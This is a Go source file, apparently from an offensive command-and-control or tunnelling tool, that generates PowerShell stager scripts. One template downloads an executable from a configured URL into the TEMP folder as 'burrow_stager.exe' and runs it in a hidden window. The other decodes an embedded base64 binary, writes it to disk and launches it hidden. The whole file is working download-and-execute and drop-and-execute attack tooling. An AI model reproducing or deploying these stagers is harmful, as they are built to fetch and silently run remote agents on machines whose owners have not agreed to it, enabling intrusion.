package payload

import (
	"strings"
)

func generatePS1(cfg Config) ([]byte, error) {
	if cfg.Embed != "" {
		return generatePS1Embedded(cfg)
	}
	args := buildAgentArgs(cfg)
	dl := downloadURL(cfg)
	template := `$s = New-Object Net.WebClient
$s.Proxy = [Net.WebRequest]::GetSystemWebProxy()
$s.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$tmp = Join-Path $env:TEMP "burrow_stager.exe"
$s.DownloadFile("DL_URL", $tmp)
$p = Start-Process $tmp -ArgumentList "-c","AGENT_ARGS" -NoNewWindow -PassThru -WindowStyle Hidden
$p.WaitForExit()
`
	out := strings.ReplaceAll(template, "DL_URL", dl)
	out = strings.ReplaceAll(out, "AGENT_ARGS", args)
	return []byte(out), nil
}

func generatePS1Embedded(cfg Config) ([]byte, error) {
	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	args := buildAgentArgs(cfg)
	template := `$b = "B64_PLACEHOLDER"
$bytes = [Convert]::FromBase64String($b)
$tmp = Join-Path $env:TEMP "burrow_stager.exe"
[IO.File]::WriteAllBytes($tmp, $bytes)
$p = Start-Process $tmp -ArgumentList "-c","AGENT_ARGS_EMBED" -NoNewWindow -PassThru -WindowStyle Hidden
$p.WaitForExit()
`
	out := strings.ReplaceAll(template, "B64_PLACEHOLDER", b64)
	out = strings.ReplaceAll(out, "AGENT_ARGS_EMBED", args)
	return []byte(out), nil
}